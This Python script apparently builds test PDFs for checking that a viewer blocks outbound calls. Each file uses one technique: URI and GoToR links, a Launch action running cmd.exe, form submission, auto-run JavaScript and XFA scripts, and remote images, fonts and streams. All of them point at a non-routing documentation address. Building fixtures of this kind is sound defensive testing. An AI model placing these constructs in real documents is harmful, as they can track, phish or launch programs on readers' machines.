"""Fictional PDFs that try to make a viewer call out: links, actions, scripts, forms and external parts.
Every address is in 203.0.113.0/24, which is reserved for documentation and never routes.
Usage: hostile_pdfs.py OUTPUT_DIR. Writes one PDF per technique and prints a JSON map of name to the area of its link."""
import json
import sys
import zlib
from pathlib import Path

HOST = "http://203.0.113.9"
TEXT = b"BT /F1 20 Tf 60 700 Td (Fictional hostile-ish sample. Click the box below.) Tj ET 0.9 0.9 1 rg 60 560 400 80 re f 0 g BT /F1 14 Tf 70 600 Td (CLICK HERE) Tj ET"
BOX = [60, 560, 460, 640]


def build(page_extra=b"", catalog_extra=b"", objects=(), annots=(), resources_extra=b"", content_extra=b"", contents=b"4 0 R"):
    """objects are raw bodies numbered from 7. annots are bodies of annotation objects, appended after them."""
    objs = list(objects)
    first_annot = 7 + len(objs)
    objs += list(annots)
    refs = b" ".join(b"%d 0 R" % (first_annot + i) for i in range(len(annots)))
    base = [
        b"<< /Type /Catalog /Pages 2 0 R " + catalog_extra + b" >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents [" + contents + b"] /Resources << /Font << /F1 5 0 R >> " + resources_extra + b" >> /Annots [" + refs + b"] " + page_extra + b" >>",
        b"<< /Length %d >>\nstream\n%s\nendstream" % (len(TEXT + content_extra), TEXT + content_extra),
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
        b"<< >>",
    ]
    allobjs = base + objs
    out, offsets = b"%PDF-1.7\n", []
    for n, body in enumerate(allobjs, 1):
        offsets.append(len(out))
        out += b"%d 0 obj\n%s\nendobj\n" % (n, body)
    xref = len(out)
    out += b"xref\n0 %d\n0000000000 65535 f \n" % (len(allobjs) + 1) + b"".join(b"%010d 00000 n \n" % o for o in offsets)
    out += b"trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(allobjs) + 1, xref)
    return out


def link(action: bytes) -> bytes:
    return b"<< /Type /Annot /Subtype /Link /Rect [60 560 460 640] /Border [0 0 1] /A " + action + b" >>"


def stream(dictionary: bytes, data: bytes = b"") -> bytes:
    return b"<< " + dictionary + b" /Length %d >>\nstream\n" % len(data) + data + b"\nendstream"


URL_FILE = b"<< /FS /URL /F (" + HOST.encode() + b"/external) >>"
ONE_PIXEL = zlib.compress(b"\xff\xff\xff")
JS = b"app.launchURL('" + HOST.encode() + b"/js', true); this.submitForm('" + HOST.encode() + b"/js-submit'); this.getURL('" + HOST.encode() + b"/js-geturl'); app.alert('x');"

CASES = {
    "uri-link": build(annots=[link(b"<< /S /URI /URI (" + HOST.encode() + b"/uri-click) >>")]),
    "gotor-link": build(annots=[link(b"<< /S /GoToR /F (" + HOST.encode() + b"/remote.pdf) /D [0 /Fit] >>")]),
    "launch-link": build(annots=[link(b"<< /S /Launch /F (" + HOST.encode() + b"/run.exe) /Win << /F (cmd.exe) /P (/c calc) >> >>")]),
    "submitform-widget": build(
        catalog_extra=b"/AcroForm << /Fields [7 0 R] /DA (/Helv 0 Tf 0 g) >>",
        annots=[b"<< /Type /Annot /Subtype /Widget /FT /Btn /Ff 65536 /T (go) /Rect [60 560 460 640] /MK << /CA (Send) >> /A << /S /SubmitForm /F (" + HOST.encode() + b"/submit) /Flags 4 >> >>"],
    ),
    "javascript-link": build(annots=[link(b"<< /S /JavaScript /JS (" + JS + b") >>")]),
    "javascript-document": build(
        catalog_extra=b"/Names << /JavaScript << /Names [(init) 7 0 R] >> >> /OpenAction 7 0 R",
        objects=[b"<< /S /JavaScript /JS (" + JS + b") >>"],
    ),
    "openaction-uri": build(catalog_extra=b"/OpenAction << /S /URI /URI (" + HOST.encode() + b"/open) >> /AA << /WC << /S /URI /URI (" + HOST.encode() + b"/close) >> >>", page_extra=b"/AA << /O << /S /URI /URI (" + HOST.encode() + b"/page-open) >> >>"),
    "xfa-stub": build(
        catalog_extra=b"/AcroForm << /Fields [] /XFA [(template) 7 0 R (datasets) 8 0 R] >>",
        objects=[
            stream(b"", b'<?xml version="1.0"?><template xmlns="http://www.xfa.org/schema/xfa-template/3.3/"><subform><event activity="initialize"><script contentType="application/x-javascript">xfa.host.gotoURL("' + HOST.encode() + b'/xfa");</script></event></subform></template>'),
            stream(b"", b'<?xml version="1.0"?><xfa:datasets xmlns:xfa="http://www.xfa.org/schema/xfa-data/1.0/"><xfa:data><url>' + HOST.encode() + b"/xfa-data</url></xfa:data></xfa:datasets>"),
        ],
    ),
    "external-stream": build(
        objects=[stream(b"/F " + URL_FILE + b" /FFilter /FlateDecode", b""), b"<< /Type /Filespec /FS /URL /F (" + HOST.encode() + b"/attached) >>"],
        catalog_extra=b"/Names << /EmbeddedFiles << /Names [(a.txt) 8 0 R] >> >>",
        contents=b"4 0 R 7 0 R",
    ),
    "remote-image-and-font": build(
        objects=[
            stream(b"/Type /XObject /Subtype /Image /Width 1 /Height 1 /ColorSpace /DeviceRGB /BitsPerComponent 8 /F " + URL_FILE, b""),
            b"<< /Type /Font /Subtype /Type1 /BaseFont /Remote /FontDescriptor 9 0 R /FirstChar 32 /LastChar 32 /Widths [500] >>",
            b"<< /Type /FontDescriptor /FontName /Remote /Flags 32 /FontBBox [0 0 1000 1000] /ItalicAngle 0 /Ascent 800 /Descent -200 /CapHeight 700 /StemV 80 /FontFile3 10 0 R >>",
            stream(b"/Subtype /Type1C /F " + URL_FILE, b""),
            stream(b"/Type /XObject /Subtype /Image /Width 1 /Height 1 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /FlateDecode /OPI << /2.0 << /F (" + HOST.encode() + b"/opi) >> >>", ONE_PIXEL),
        ],
        resources_extra=b"/XObject << /Im0 7 0 R /Im1 11 0 R >> /Font << /F2 8 0 R >>",
        content_extra=b" q 100 0 0 100 400 400 cm /Im0 Do Q q 100 0 0 100 500 400 cm /Im1 Do Q BT /F2 12 Tf 70 500 Td (x) Tj ET",
    ),
    "everything": build(
        catalog_extra=b"/OpenAction << /S /URI /URI (" + HOST.encode() + b"/open) >> /AcroForm << /Fields [] /XFA [(template) 7 0 R] >> /Names << /JavaScript << /Names [(init) 8 0 R] >> >>",
        objects=[stream(b"", b'<template><script>xfa.host.gotoURL("' + HOST.encode() + b'/xfa");</script></template>'), b"<< /S /JavaScript /JS (" + JS + b") >>"],
        annots=[link(b"<< /S /URI /URI (" + HOST.encode() + b"/everything) /Next << /S /GoToR /F (" + HOST.encode() + b"/next) /D [0 /Fit] >> >>")],
    ),
}


def main(out: str) -> None:
    folder = Path(out)
    folder.mkdir(parents=True, exist_ok=True)
    for name, body in CASES.items():
        (folder / f"{name}.pdf").write_bytes(body)
    print(json.dumps({"names": sorted(CASES), "box": BOX, "page": [612, 792]}))


if __name__ == "__main__":
    main(sys.argv[1])
